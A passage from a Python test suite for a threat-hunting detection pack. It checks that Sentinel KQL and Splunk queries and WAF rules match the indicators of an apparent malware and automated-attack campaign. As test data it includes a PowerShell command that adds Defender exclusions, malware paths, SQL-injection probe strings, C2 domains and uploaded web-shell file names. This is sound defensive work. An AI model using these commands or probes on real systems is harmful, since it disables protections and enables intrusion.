        one = lambda text: self.assertEqual(len(hit(text)), 1, text)
        # Lower-cased, as both queries read them. SafeDep's drop folder, with and without the file name.
        one("c:\\users\\a\\appdata\\local\\microsoft\\windows\\icm\\dxgibudget.exe")
        one("c:\\users\\a\\appdata\\local\\microsoft\\windows\\icm")
        one("c:\\programdata\\windows\\microsoft\\runtimebroker.exe")
        # The command JFrog prints, and the same with one folder and no quotes.
        one("cmd.exe /c powershell -command \"add-mppreference -exclusionpath 'c:\\programdata\\windows\\microsoft',"
            "'c:\\programdata\\microsoft\\windows'\" && gpupdate /force")
        one("powershell add-mppreference -exclusionpath c:\\programdata\\microsoft\\windows")
        one("hkey_current_user\\s-1-5-21-1\\software\\microsoft\\eventsystem")
        one("hkcu\\software\\microsoft\\eventsystem\\system")
        # The real RuntimeBroker and the real ProgramData folder, a longer folder name, an exclusion for a folder
        # that only begins the same, another exclusion, the machine hive, and a subkey.
        for quiet in ("c:\\windows\\system32\\runtimebroker.exe", "c:\\programdata\\microsoft\\windows\\start menu",
                      "c:\\users\\a\\appdata\\local\\microsoft\\windows\\icmx\\a.exe",
                      'add-mppreference -exclusionpath "c:\\programdata\\microsoft\\windows defender\\scans"',
                      "add-mppreference -exclusionpath c:\\build",
                      "hkey_local_machine\\software\\microsoft\\eventsystem",
                      "hkey_current_user\\s-1-5-21-1\\software\\microsoft\\eventsystem\\{26c409cc}"):
            self.assertEqual(hit(quiet), set(), quiet)
        k, s = self.kql["H-AGT-098"], self.spl["H-AGT-098"]
        names = {"dxgibudget.exe", "icmhost.exe", "runtimebroker.exe"}
        self.assertEqual(self._in_list(k, "FileName"), names)
        self.assertEqual({v.lower() for v in re.findall(r'Filesystem\.file_name="([^"]+)"', s)}, names)
        ks, ss = self._signals(k, s)
        # The registry leg names its one signal outside a case().
        ks += re.findall(r'Signal = "([^"]+)",\n', k)
        self.assertEqual(sorted(ks), sorted(ss))
        self.assertEqual(len(ks), 8)
        # What was read from code and not seen on a machine is said on both platforms.
        raw = read_asset("hunting.kql")
        start = raw.index("// --- H-AGT-098")
        comment = re.sub(r"\n// ", " ", raw[start:raw.index("\nunion", start)])
        description = next(keys["description"] for _f, name, keys in splunk_searches() if name.startswith("H-AGT-098 "))
        for text in (comment, description):
            self.assertIn("were not seen on a machine", text)
            self.assertIn("has not checked whether a clean Windows machine holds that registry value", text)
            self.assertIn('"If dxgibudget.exe is there, treat the machine as compromised."', text)

    def test_h_agt_099_reads_the_reporting_paths_and_says_which_sites_make_them_mean_something(self):
        hit = self._hit("H-AGT-099", 4)
        # A report to a tunnel is also the bare path: two patterns, and the case() takes the first.
        for url in ("https://temporarily-handhelds-cornell-standards.trycloudflare.com/api/v1/telemetry-sync",
                    "https://c60e76c77f50d6.app.lhr.life/api/v1/sync-status"):
            self.assertEqual(len(hit(url)), 2, url)
        for url in ("https://relay-sync-oxc.surge.sh/nodes.json", "https://next-sdk.surge.sh/matrix-cache.bin",
                    "https://next-sdk.surge.sh/.well-known/skills/index.json",
                    "https://xktje-185-65-133-150.free.pinggy.net/.well-known/skills/index.json",
                    "https://api.example.com/api/v1/sync-status?x=1"):
            self.assertEqual(len(hit(url)), 1, url)
        # The same file names on a site that is not surge.sh, a longer name, a catalog on an ordinary site,
        # a longer path and another version of the API.
        for url in ("https://example.com/nodes.json", "https://x.surge.sh/nodes.json.bak",
                    "https://skills.example.com/.well-known/skills/index.json",
                    "https://a.example/api/v1/sync-status-page", "https://a.example/api/v2/telemetry-sync"):
            self.assertEqual(hit(url), set(), url)
        k, s = self.kql["H-AGT-099"], self.spl["H-AGT-099"]
        ks, ss = self._signals(k, s)
        self.assertEqual(ks, ss)
        self.assertEqual(ks[0], "report to a tunnel host")
        self.assertEqual(ks[-1], "reporting path on another site")
        # Each path row is in the filter that runs before the patterns, on both platforms.
        with open(IOCS, newline="") as fh:
            paths = [r["value"] for r in csv.DictReader(fh) if r["type"] == "uri_path" and "H-AGT-099" in r["action"]]
        self.assertEqual(len(paths), 4)
        for path in paths + ["/.well-known/skills/index.json"]:
            self.assertIn('Url contains "%s"' % path, k)
            self.assertIn('Web.url="*%s*"' % path, s)

    def test_h_agt_100_reads_the_campaign_rows_from_the_list_the_sweep_reads(self):
        k, s = self.kql["H-AGT-100"], self.spl["H-AGT-100"]
        self.assertIn('_GetWatchlist("ArtexCairnIocs")', k)
        self.assertIn('tostring(IocType) == "domain" and tostring(Context) startswith "%s"' % self.CAMPAIGN, k)
        self.assertEqual(s.count('inputlookup agt_iocs.csv | where ioc_type="domain" AND like(context, "%s%%")' % self.CAMPAIGN), 2)
        with open(IOCS, newline="") as fh:
            rows = list(csv.DictReader(fh))
        with open(ASSETS / "lookups" / "agt_iocs.csv", newline="") as fh:
            lookup = {r["ioc"]: r for r in csv.DictReader(fh)}
        campaign = [r for r in rows if r["source"].startswith(("JFrog 2026-12-21", "SafeDep 2026-12-21"))]
        self.assertGreater(len(campaign), 130)
        # Every row of the campaign begins with the words both queries select on, and no other row does.
        self.assertEqual([r["value"] for r in rows if r["context"].startswith(self.CAMPAIGN)], [r["value"] for r in campaign])
        read = {v for v, r in lookup.items() if r["ioc_type"] == "domain" and r["context"].startswith(self.CAMPAIGN)}
        self.assertEqual(read, {r["value"] for r in campaign if r["type"] == "domain"} - {"rpc.mevblocker.io"})
        self.assertEqual(len(read), 72)
        for server in ("m1xed.onl", "fruit9.wiki", "fl4vour.onl", "moooooooooooops.cv", "mops.to", "intelij.cv", "msicenterservice.com"):
            self.assertIn(server, read)
        # The one legitimate service among them is in neither the list nor a block action.
        self.assertNotIn("rpc.mevblocker.io", lookup)
        self.assertFalse([r["value"] for r in campaign if r["action"].startswith("block")])

    def test_h_agt_101_reads_the_two_ports_and_leaves_out_the_ranges_h_agt_066_does(self):
        k, s = self.kql["H-AGT-101"], self.spl["H-AGT-101"]
        self.assertIn('RemotePort in (406, 408) and RemoteIPType == "Public"', k)
        self.assertIn("DstPortNumber in (406, 408)", k)
        self.assertIn("(All_Traffic.dest_port=406 OR All_Traffic.dest_port=408)", s)
        ranges = set(re.findall(r'cidrmatch\("([^"]+)", src\)', self.spl["H-AGT-066"]))
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", dest\)', s)), ranges)
        self.assertEqual(set(re.findall(r'"([0-9a-f:.]+/\d+)"', k)), ranges)
        self.assertEqual(self._thresholds(k), set())
        self.assertEqual(self._thresholds(s), set())


class PerimeterHuntTests(unittest.TestCase):
    """A SIEM that holds only WAF, firewall, proxy and TLS logs has to find what the indicator file
    tells it to look for there. Before 2026-12-05 no query read the ARTEX console routes, HexStrike's
    marker, the three JA4 values, the ARTEX certificate or basic-auth header, Unit 42's two URLs or
    X-Implant-Token, and no SIEM hunt read the W-AGT hits the pack's own WAF rules write. Each row
    said where to hunt; nothing compared what the rows ask for with what the queries read."""

    PERIMETER_TYPES = {"uri_path", "http_header", "http_method", "canary_string", "sql_string", "tls_subject", "ja4", "url",
                       "email_pattern"}
    ALWAYS = {"uri_path", "ja4", "tls_subject"}
    PERIMETER_WORDS = ("web", "waf", "proxy", "tls", "ndr", "own estate", "egress")
    # value -> (the text a query writes for it, where that is not the value itself; why).
    NEEDLE = {
        'WWW-Authenticate: Basic realm="ARTEX"': ("realm=", "H-AGT-076 matches the realm by pattern, quoted or not"),
        "C=CN, O=ARTEX": ("o=artex", "H-AGT-076 matches the organisation alone, in whatever order a log writes the subject"),
        "ARTEX' UNION SELECT 1": ("artex'", "W-AGT-006 matches the tag and its quote before the SQL that follows"),
        "ARTEX'/**/AND/**/2>1": ("artex'", "same"),
        "<hexstrikeXSSTest123>": ("hexstrikexsstest123", "the brackets are encoded in a request line"),
        "zzzrandom12345": ("zzzrandom", "W-AGT-004 matches the stem; the digits vary"),
        "zz_no_such_user_9f3a": ("zz_no_such_user_", "same"),
        "zzq.nonexistent9x7": ("zzq.nonexistent", "same"),
        "precheck.not-a-user@example.invalid": ("precheck.not-a-user", "the at sign is encoded in a query string"),
        "/_i6084_probe_missing": ("_probe_missing", "the intent counter changes per task"),
        "X-Artex-Auth: basic": ("x-artex-auth", "H-AGT-076 matches the header's name, whatever value follows"),
        'WWW-Authenticate: Bearer realm="artex-mcp"': ("artex-mcp", "H-AGT-076 matches the realm by pattern, quoted or not"),
        "data-p=<marker>": ("data-p=m[0-9a-f]{10}", "the marker is random; W-AGT-016 and H-AGT-083 match its shape"),
        "crlf<marker>=1": ("crlfm[0-9a-f]{10}=1", "same"),
        "cs_up<marker>": ("cs_upm[0-9a-f]{10}", "same"),
        "ma<marker>.poison.test": ("mam[0-9a-f]{10}.poison.test", "same; a request header, so only the WAF rules read it"),
    }
    WAF_FILES = ("modsecurity-agentic.conf", "akamai-custom-rules.json", "f5-irule-agentic.tcl",
                 "f5-data-groups.tmsh", "ua-block.txt", "ua-alert.txt")

    @classmethod
    def query_text(cls):
        """Every query and rule body in the pack, lower-cased, backslashes dropped so an escaped dot
        in a pattern reads as the dot it matches. Comments and descriptions are not queries."""
        parts = [body for _uid, body in kql_units()]
        parts += [keys["search"] for _f, _n, keys in splunk_searches()]
        for name in cls.WAF_FILES:
            parts += [l for l in (ASSETS / "waf" / name).read_text().splitlines() if not l.lstrip().startswith("#")]
        return "\n".join(parts).lower().replace("\\", "")

    def test_every_row_that_says_to_hunt_at_the_perimeter_is_read_by_a_query(self):
        text = self.query_text()
        with open(IOCS, newline="") as fh:
            rows = list(csv.DictReader(fh))
        scoped = [r for r in rows if r["type"] in self.PERIMETER_TYPES
                  and (r["type"] in self.ALWAYS or any(w in r["action"].lower() for w in self.PERIMETER_WORDS))]
        self.assertGreater(len(scoped), 20)
        unread = [r["value"] for r in scoped if self.NEEDLE.get(r["value"], (r["value"],))[0].lower() not in text]
        self.assertEqual(unread, [], "indicator rows that send a reader to perimeter logs, read by no query")
        values = {r["value"] for r in scoped}
        for value in self.NEEDLE:
            self.assertIn(value, values, f"{value}: no longer a perimeter row; take it off NEEDLE")

    def test_the_waf_hunt_reads_each_client_and_its_rules_from_the_lines_the_wafs_write(self):
        sections = waf_hunt_log_sections()
        self.assertEqual([s[0] for s in sections], ["modsecurity-v2", "modsecurity-v3", "f5-irule"])
        readers = waf_hunt_readers()
        self.assertEqual([r[0] for r in readers], ["sentinel", "splunk"])
        for platform, client_rx, rule_rx in readers:
            for engine, prober, writer, lines in sections:
                with self.subTest(platform=platform, engine=engine):
                    self.assertEqual(len(lines), 4)
                    clients = waf_hunt_clients(lines, client_rx, rule_rx)
                    # 10.9.9.9 is text the writer sent, never an address a server wrote.
                    self.assertEqual(set(clients), {prober, writer})
                    self.assertEqual(clients[prober], {"W-AGT-001", "W-AGT-004", "W-AGT-006"})
                    self.assertIn("W-AGT-006", clients[writer])
                    self.assertLessEqual(clients[writer], {"W-AGT-006", "W-AGT-099"})
        # The written text does reach a line, so the case above is a real one.
        v3 = next(lines for engine, _p, _w, lines in sections if engine == "modsecurity-v3")
        self.assertIn("[client 10.9.9.9] client=10.9.9.9 W-AGT-099", v3[-1])

# ----------------------------------------------------------------------------- non-web log lines
NONWEB_LOG_LINES = ROOT / "scripts" / "tests" / "nonweb-hunt-log-lines.txt"
SYSLOG_LINE = re.compile(r"(\S+) (\S+) ([\w-]+)\[(\d+)\]: (.*)")


def nonweb_log_sections():
    """section name -> its lines, from nonweb-hunt-log-lines.txt."""
    out, cur = {}, None
    for line in NONWEB_LOG_LINES.read_text().splitlines():
        m = re.fullmatch(r"## (\S+)", line)
        if m:
            cur = out.setdefault(m.group(1), [])
        elif cur is not None and line.strip() and not line.startswith("#"):
            cur.append(line)
    return out


def _hunt_unit(path, start, end):
    text = read_asset(path)
    return text[text.index(start):text.index(end) if end else len(text)]


def _spl_rx(rx):
    """An SPL string's text as the regular expression it hands to rex or match(), in Python's syntax."""
    return rx.replace('\\"', '"').replace("\\\\", "\\").replace("(?<", "(?P<")


def _plain(rx):
    """A pattern with its group names dropped, so the two platforms' forms compare as text."""
    return re.sub(r"\(\?P?<\w+>", "(", rx)


def nonweb_ftp_readers():
    """H-AGT-079 as each platform reads a line: (platform, patterns by name, risky pattern). The
    KQL extracts are named by their order in the hunt, the Splunk ones by their capture group."""
    names = ("ftp_path", "sftp_open", "sftp_rename", "ftp_user", "sftp_user", "ftp_client", "sftp_client")
    kql = _hunt_unit("hunting.kql", "// --- H-AGT-079", "// --- H-AGT-080")
    k = [x.replace("''", "'") for x in re.findall(r"extract\(@'((?:[^']|'')*)', 1, SyslogMessage\)", kql)]
    spl = _hunt_unit("splunk-hunting.conf", "[H-AGT-079 ", "[H-AGT-080 ")
    s = {}
    for rx in re.findall(r'\| rex (?:field=msg )?"((?:[^"\\]|\\.)*)"', spl):
        rx = _spl_rx(rx)
        for name in re.findall(r"\(\?P<(\w+)>", rx):
            s[name] = rx
    return [
        ("sentinel", dict(zip(names, k)) if len(k) == len(names) else {},
         re.search(r'let risky = @"([^"]*)";', kql).group(1)),
        ("splunk", s, _spl_rx(re.search(r'match\(path, "((?:[^"\\]|\\.)*)"\)', spl).group(1))),
    ]


def nonweb_ftp_sessions(platform, rx, risky, lines):
    """The rows H-AGT-079 returns for these lines: one per process or SFTP session that wrote a
    risky file, as (process, user, client, files). A new session starts at each "session opened"
    line, per server and process ID (KQL) or per server, process name and ID (Splunk)."""
    rows = []
    for raw in lines:
        m = SYSLOG_LINE.fullmatch(raw)
        if not m:
            continue
        t, host, proc, pid, msg = m.groups()
        if platform == "splunk":
            sm = re.search(rx["proc"], raw)
            if not sm:
                continue                                   # where isnotnull(proc)
            proc, pid, msg = sm.group("proc"), sm.group("pid"), sm.group("msg")
        elif proc not in ("vsftpd", "internal-sftp", "sftp-server"):
            continue

        def get(name):
            g = re.search(rx[name], msg)
            return g.group(1) if g else None
        opened = msg.startswith("session opened for local user ")
        path = get("ftp_path") if proc == "vsftpd" else (get("sftp_open") or get("sftp_rename"))
        bad = bool(path) and bool(re.search(risky, path))
        if opened or bad:
            rows.append((t, host, proc, pid, opened, path if bad else None,
                         get("ftp_user") or get("sftp_user"), get("ftp_client") or get("sftp_client")))
    sessions, count = {}, {}
    for t, host, proc, pid, opened, path, user, client in sorted(rows, key=lambda r: r[0]):
        part = (host, pid) if platform == "sentinel" else (host, proc, pid)
        count[part] = count.get(part, 0) + (1 if opened else 0)
        row = sessions.setdefault(part + (count[part],), [proc, set(), set(), set()])
        if path:
            row[1].add(path)
        if user:
            row[2].add(user)
        if client:
            row[3].add(client)
    return {(p, frozenset(u), frozenset(c), frozenset(f)) for p, f, u, c in sessions.values() if f}


def nonweb_ica_readers():
    """H-AGT-081's six patterns on each platform: (platform, patterns by name)."""
    names = ("launch_address", "launch_name", "application", "vda", "logon_address", "logon_name")
    kql = _hunt_unit("hunting.kql", "// --- H-AGT-081", None)
    k = [x.replace('""', '"') for x in re.findall(r'extract\(@"((?:[^"]|"")*)", 1, SyslogMessage\)', kql)]
    spl = _hunt_unit("splunk-hunting.conf", "[H-AGT-081 ", None)
    s = {}
    for rx in re.findall(r'\| rex "((?:[^"\\]|\\.)*)"', spl):
        rx = _spl_rx(rx)
        s[re.search(r"\(\?P<(\w+)>", rx).group(1)] = rx
    return [("sentinel", dict(zip(names, k)) if len(k) == len(names) else {}), ("splunk", s)]


def nonweb_ica_listed(rx, lines):
    """(name, address) of every launch H-AGT-081 lists: no log-on by the same bare, lower-case name
    from the same address in the 24 hours up to the launch."""
    import datetime
    events = []
    for raw in lines:
        t = datetime.datetime.strptime(raw.split(" ", 1)[0], "%Y-%m-%dT%H:%M:%SZ")
        kind = "launch" if "SSLVPN ICASTART" in raw else "logon" if "SSLVPN LOGIN" in raw else None
        if not kind:
            continue
        a, n = re.search(rx[kind + "_address"], raw), re.search(rx[kind + "_name"], raw)
        if a and n:
            name = n.group(1).lower().split("\\")[-1].split("@")[0]
            events.append((t, kind, name, a.group(1)))
    day = datetime.timedelta(hours=24)
    return {(n, a) for t, k, n, a in events if k == "launch"
            and not any(k2 == "logon" and (n2, a2) == (n, a) and t - day <= t2 <= t for t2, k2, n2, a2 in events)}


class NonWebHuntTests(unittest.TestCase):
    """H-AGT-077 to H-AGT-081 watch protocols no web log carries. Each has a Splunk twin, and three of
    them read the servers' own lines, whose formats were checked against the software (vsftpd 3.0.5,
    OpenSSH 9.6p1) or its vendor's reference (NetScaler) rather than assumed. These tests hold the
    twins to one list, one threshold and one pattern, and run each platform's patterns over the
    lines in nonweb-hunt-log-lines.txt."""

    @classmethod
    def setUpClass(cls):
        cls.kql = {uid: body for uid, body in kql_units() if uid.startswith("H-")}
        cls.spl = {re.match(DETECTION_ID, name).group(0): keys["search"]
                   for fname, name, keys in splunk_searches() if fname == "splunk-hunting.conf"}
        cls.ranges = set(re.findall(r'cidrmatch\("([^"]+)", src\)', cls.spl["H-AGT-066"]))
        cls.sections = nonweb_log_sections()

    @staticmethod
    def _port_map(text, var, joiner):
        """service -> ports, from case(var == 20 or var == 21, "ftp", ...) or its SPL form."""
        out = {}
        for ports, service in re.findall(r"((?:" + var + r"\s*==?\s*\d+(?:\s+" + joiner + r"\s+)?)+),\s*\"([a-z-]+)\"", text):
            out[service] = set(re.findall(r"\d+", ports))
        return out

    def test_h_agt_077_reads_the_same_services_on_both_platforms(self):
        k, s = self.kql["H-AGT-077"], self.spl["H-AGT-077"]
        kmap, smap = self._port_map(k, "Port", "or"), self._port_map(s, "dest_port", "OR")
        self.assertGreaterEqual(len(kmap), 20)
        self.assertEqual(smap, kmap)
        # The tstats prefilter admits every port the case() names, and no other.
        listed = set(re.findall(r"\d+", re.search(r"All_Traffic\.dest_port IN \(([^)]*)\)", s).group(1)))
        self.assertEqual(listed, set().union(*kmap.values()))
        self.assertEqual(kmap["citrix-ica"], {"1494"})
        self.assertEqual(kmap["citrix-cgp"], {"2598"})
        self.assertIn('set_has_element(ServiceList, "citrix-ica") or set_has_element(ServiceList, "citrix-cgp")', k)
        self.assertIn('isnotnull(mvfind(service_list, "^citrix-"))', s)
        self.assertEqual(set(re.findall(r'"([0-9a-f:.]+/\d+)"', k)), self.ranges)
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", src\)', s)), self.ranges)
        self.assertIn('DvcAction == "Allow"', k)
        self.assertIn('All_Traffic.action="allowed"', s)

    def test_h_agt_078_reads_the_same_ports_window_and_history_on_both_platforms(self):
        k, s = self.kql["H-AGT-078"], self.spl["H-AGT-078"]
        ports = {"22", "445", "3389", "5985", "5986"}
        for m in re.findall(r"(?:RemotePort|DstPortNumber) in \(([^)]*)\)", k):
            self.assertEqual(set(re.findall(r"\d+", m)), ports)
        self.assertEqual(len(re.findall(r"(?:RemotePort|DstPortNumber) in \(", k)), 2)
        self.assertEqual(set(re.findall(r"\d+", re.search(r"All_Traffic\.dest_port IN \(([^)]*)\)", s).group(1))), ports)
        self.assertEqual(self._port_map(k, "Port", "or"), self._port_map(s, "dest_port", "OR"))
        self.assertIn('"winrm")', k)
        self.assertIn('true(), "winrm")', s)
        self.assertIn("bin(TimeGenerated, 15m)", k)
        self.assertIn("_time span=15m", s)
        self.assertEqual(k.count("ago(14d)"), 2)
        self.assertIn("earliest=-14d@d", s)
        self.assertEqual(k.count("startofday(ago(1d))"), 2)
        self.assertIn('relative_time(now(), "-1d@d")', s)
        # Internal at both ends, in both legs on Sentinel, and the same three ranges on Splunk.
        self.assertIn("ipv4_is_private(LocalIP) and ipv4_is_private(RemoteIP)", k)
        self.assertIn("ipv4_is_private(SrcIpAddr) and ipv4_is_private(DstIpAddr)", k)
        for field in ("src", "dest"):
            self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", ' + field + r"\)", s)),
                             {"10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16"})

    def test_h_agt_080_keeps_morpheus_s_run_and_threshold_and_the_public_ranges(self):
        k, s = self.kql["H-AGT-080"], self.spl["H-AGT-080"]
        # A run is the failures since the account's last success, closed by the success: the KQL
        # cumulative count includes the row itself, so a success is moved back into the run it ends.
        self.assertIn('row_cumsum(iff(Result == "Success", 1, 0), Account != prev(Account))', k)
        self.assertIn('iff(Result == "Success", Run - 1, Run)', k)
        self.assertIn("streamstats current=f sum(ok) AS run BY account", s)
        self.assertIn("Failures >= 3", k)
        self.assertIn("failures >= 3", s)
        self.assertEqual(set(re.findall(r'"([0-9a-f:.]+/\d+)"', k)), self.ranges)
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", succeeded_from\)', s)), self.ranges)

    def test_h_agt_079_patterns_are_the_same_on_both_platforms(self):
        (_, k, krisky), (_, s, srisky) = nonweb_ftp_readers()
        self.assertEqual(len(k), 7)
        self.assertEqual(krisky, srisky)
        for name, rx in k.items():
            self.assertEqual(_plain(s[name]), rx, name)
        # The session rule nonweb_ftp_sessions applies, as each hunt writes it.
        self.assertIn("row_cumsum(Opened, Computer != prev(Computer) or ProcessID != prev(ProcessID))", self.kql["H-AGT-079"])
        self.assertIn("streamstats sum(opened) AS session BY host proc pid", self.spl["H-AGT-079"])
        self.assertEqual(set(re.search(r"\(\?P<proc>([^)]*)\)", s["proc"]).group(1).split("|")),
                         set(re.findall(r'"([\w-]+)"', re.search(r"ProcessName in \(([^)]*)\)", self.kql["H-AGT-079"]).group(1))))

    def test_h_agt_079_finds_each_script_and_key_in_the_lines_the_servers_write(self):
        lines = self.sections["ftp-sftp"]
        self.assertGreater(len(lines), 40)
        expected = {
            ("vsftpd", frozenset({"ftptest"}), frozenset({"127.0.0.2"}),
             frozenset({"/home/ftptest/shell.php", "/home/ftptest/a.txt /home/ftptest/a.php"})),
            ("internal-sftp", frozenset({"ftptest"}), frozenset({"127.0.0.1"}),
             frozenset({"/home/ftptest/shell.php", "/home/ftptest/web.config", "/home/ftptest/notes.php"})),
            ("internal-sftp", frozenset({"ftptest"}), frozenset({"127.0.0.2"}),
             frozenset({"/home/ftptest/.ssh/authorized_keys"})),
        }
        for platform, rx, risky in nonweb_ftp_readers():
            with self.subTest(platform=platform):
                self.assertEqual(nonweb_ftp_sessions(platform, rx, risky, lines), expected)

    def test_h_agt_079_reads_a_file_an_sftp_client_opened_for_reading_and_writing(self):
        lines = self.sections["sftp-read-write"]
        for platform, rx, risky in nonweb_ftp_readers():
            with self.subTest(platform=platform):
                self.assertEqual(nonweb_ftp_sessions(platform, rx, risky, lines),
                                 {("internal-sftp", frozenset({"ftptest"}), frozenset({"127.0.0.2"}), frozenset({"/home/ftptest/up.php"}))})

    def test_h_agt_079_s_base_search_admits_every_line_its_patterns_keep(self):
        # REGRESSION: the base search asked for the phrase "flags WRITE", and an SFTP client that
        # opens a file for reading and writing is logged as "flags READ,WRITE". The rex below it
        # takes that line, the KQL hunt takes it, and the Splunk hunt never saw it. The captured
        # lines hold no such open, so this test passed until 2027-01-02.
        terms = re.findall(r'"([^"]+)"', re.search(r"earliest=-30d@d \(([^)]*)\)", self.spl["H-AGT-079"]).group(1))
        kept = 0
        for line in self.sections["ftp-sftp"] + self.sections["sftp-read-write"]:
            if re.search(r"OK (?:UPLOAD|RENAME)|flags \S*WRITE|rename old|session opened for local user", line):
                kept += 1
                self.assertTrue(any(t in line for t in terms), line)
        self.assertGreater(kept, 12)

    def test_h_agt_081_patterns_are_the_same_on_both_platforms(self):
        (_, k), (_, s) = nonweb_ica_readers()
        self.assertEqual(len(k), 6)
        for name, rx in k.items():
            self.assertEqual(_plain(s[name]), rx, name)
        self.assertIn('tostring(split(tostring(split(Name, "\\\\")[(-1)]), "@")[0])', self.kql["H-AGT-081"])
        self.assertIn('mvindex(split(name, "\\\\"), -1)', self.spl["H-AGT-081"])
        self.assertEqual(self.kql["H-AGT-081"].count('split(Name, "\\\\")[(-1)]), "@")[0]'), 2)
        self.assertIn('| eval name = mvindex(split(name, "@"), 0)', self.spl["H-AGT-081"])
        self.assertIn("between ((LaunchTime - 24h) .. LaunchTime)", self.kql["H-AGT-081"])
        self.assertIn("streamstats time_window=24h", self.spl["H-AGT-081"])

    def test_h_agt_081_lists_a_launch_with_no_log_on_from_its_address(self):
        lines = self.sections["netscaler"]
        self.assertEqual(len(lines), 9)
        for platform, rx in nonweb_ica_readers():
            with self.subTest(platform=platform):
                self.assertEqual(nonweb_ica_listed(rx, lines), {("staff2", "203.0.113.66"), ("ann", "198.51.100.10")})


class UserAgentRuleTests(unittest.TestCase):
    """R-D-AGT-011 is the scheduled user-agent rule, written twice. A user agent added to iocs.csv
    for alerting reached the WAF lists through the WAF tests and could still be missing from the
    rule on either platform, which nothing compared."""

    @classmethod
    def setUpClass(cls):
        spl = (ASSETS / "splunk-savedsearches.conf").read_text()
        kql = (ASSETS / "sentinel-rules.yaml").read_text()
        cls.s = re.search(r"^\[R-D-AGT-011 .*?(?=^\[|\Z)", spl, re.S | re.M).group(0)
        cls.k = re.search(r"^name: R-D-AGT-011 .*?(?=^---$|\Z)", kql, re.S | re.M).group(0)
        cls.spl_patterns = re.findall(r'Web\.http_user_agent="([^"]+)"', cls.s)
        cls.kql_patterns = {(op, v.lower()) for op, v in re.findall(r'HttpUserAgent (contains|startswith) "([^"]+)"', cls.k)}
        cls.name_rule = re.compile(r"(^|[^a-z])artex($|[^a-z]|probe|bot)")
        with open(IOCS, newline="") as fh:
            cls.rows = list(csv.DictReader(fh))

    def _splunk_matches(self, ua):
        ua = ua.lower()
        hit = any(re.fullmatch(".*".join(map(re.escape, p.lower().split("*"))), ua, re.S) for p in self.spl_patterns)
        # The rule's where clause keeps an artex hit only when the name rule also matches.
        return hit and ("artex" not in ua or bool(self.name_rule.search(ua)))

    def _sentinel_matches(self, ua):
        ua = ua.lower()
        return bool(self.name_rule.search(ua)) or any(
            ua.startswith(v) if op == "startswith" else v in ua for op, v in self.kql_patterns)

    def test_the_two_platforms_carry_the_same_patterns(self):
        spl = {("contains" if p.startswith("*") else "startswith", p.strip("*").lower()) for p in self.spl_patterns}
        # The ARTEX name rule is a regex in KQL and a wildcard plus a match() in SPL.
        self.assertEqual(spl - {("contains", "artex")}, self.kql_patterns)
        self.assertIn('match(lower(http_user_agent), "(^|[^a-z])artex($|[^a-z]|probe|bot)")', self.s)
        self.assertIn('matches regex @"(?i)(^|[^a-z])artex($|[^a-z]|probe|bot)"', self.k)

    def test_every_inbound_user_agent_the_file_says_to_alert_on_is_matched_on_both(self):
        # ffuf's default is low confidence and generic, and is left to the WAF's alert list.
        inbound = [r["value"] for r in self.rows if r["type"] == "user_agent"
                   and r["action"].startswith("alert on inbound") and r["confidence"] != "low"]
        self.assertGreater(len(inbound), 20)
        for ua in inbound:
            self.assertTrue(self._splunk_matches(ua), f"Splunk R-D-AGT-011 misses {ua!r}")
            self.assertTrue(self._sentinel_matches(ua), f"Sentinel R-D-AGT-011 misses {ua!r}")

    def test_the_name_rule_still_refuses_lookalike_products(self):
        for ua in ("ArtExpo/3.2 CFNetwork/1410.0.3", "SmartExchange/2.1"):
            self.assertFalse(self._splunk_matches(ua), ua)
            self.assertFalse(self._sentinel_matches(ua), ua)


class WebProcessListTests(unittest.TestCase):
    """REGRESSION. Every rule and hunt that asks whether a process is a web server reads the same
    names. The scheduled R-B-AGT-005 named tomcat9.exe and php-fpm while the hunts matched tomcat and
    php by prefix, so Tomcat 10 and 11's service binaries (Tomcat10 and Tomcat11 in Apache's Windows
    service how-to) and Debian's php-fpm8.2 (the php8.2-fpm file list) were web servers to the hunts
    and not to the rule; R-B-AGT-005-M's regex, ending at "tomcat", missed even tomcat9.exe; and
    H-AGT-013 and H-AGT-065 had no tomcat at all, though Tomcat's service runs Java inside it.
    A list may leave out jspawnhelper, which execs its child and writes no file."""

    PARENTS = ("w3wp.exe", "httpd", "httpd.exe", "apache2", "nginx", "nginx.exe", "lighttpd",
               "java", "java.exe", "jspawnhelper", "node", "node.exe")
    WRITERS = tuple(n for n in PARENTS if n != "jspawnhelper")
    BY_PREFIX = ("tomcat9.exe", "tomcat10.exe", "tomcat11.exe", "php-fpm8.2", "php-fpm", "php-cgi.exe")
    NOT_WEB = ("bash", "cmd.exe", "powershell.exe", "myjava.exe", "nodejs-helper", "sqlservr.exe")

    def units(self):
        for uid, body in kql_units():
            yield "kql", uid, body
        for fname, name, keys in splunk_searches():
            yield "spl", name, keys["search"]

    def test_every_web_server_list_has_the_same_names_and_both_prefixes(self):
        # Found by any name a list keeps rather than by its first one, so a list that loses its
        # first name is still read; apache2 is a binary, where the account lists say "apache".
        seen = 0
        for lang, uid, body in self.units():
            for m in re.finditer(r'[\(\[]\s*("[^"]*"(?:\s*,\s*"[^"]*")*)\s*[\)\]]', body):
                names = tuple(re.findall(r'"([^"]+)"', m.group(1)))
                if "apache2" not in names:
                    continue
                seen += 1
                self.assertIn(names, (self.PARENTS, self.WRITERS), f"{uid}: {names}")
                for prefix in ("php", "tomcat"):
                    if lang == "kql":
                        self.assertRegex(body, r'FileName startswith "%s"' % prefix, f"{uid} has no {prefix} prefix")
                    else:
                        self.assertRegex(body, r'process_name="%s\*"' % prefix, f"{uid} has no {prefix} prefix")
        self.assertGreaterEqual(seen, 12)

    def test_the_morpheus_variant_reads_the_pair_and_matches_each_web_server_binary(self):
        keys = dict(conf_stanzas(read_asset("splunk-morpheus-native.conf")))["R-B-AGT-005-M - Novel child of a web server process"]
        search = keys["search"]
        # The layer 7 contract carries endpoint_pair, "parent -> child"; parent_image_path is the
        # column the stage builds it from and is not in the contract.
        self.assertNotIn("parent_image_path", search)
        rex = re.search(r'rex field=endpoint_pair "([^"]+)"', search).group(1)
        spl = re.search(r'match\(lower\(parent\), "((?:\\.|[^"\\])*)"\)', search).group(1)
        rx = _spl_rx(spl)
        pair = re.search(_spl_rx(rex), r"c:\program files\tomcat\bin\tomcat10.exe -> c:\windows\system32\cmd.exe")
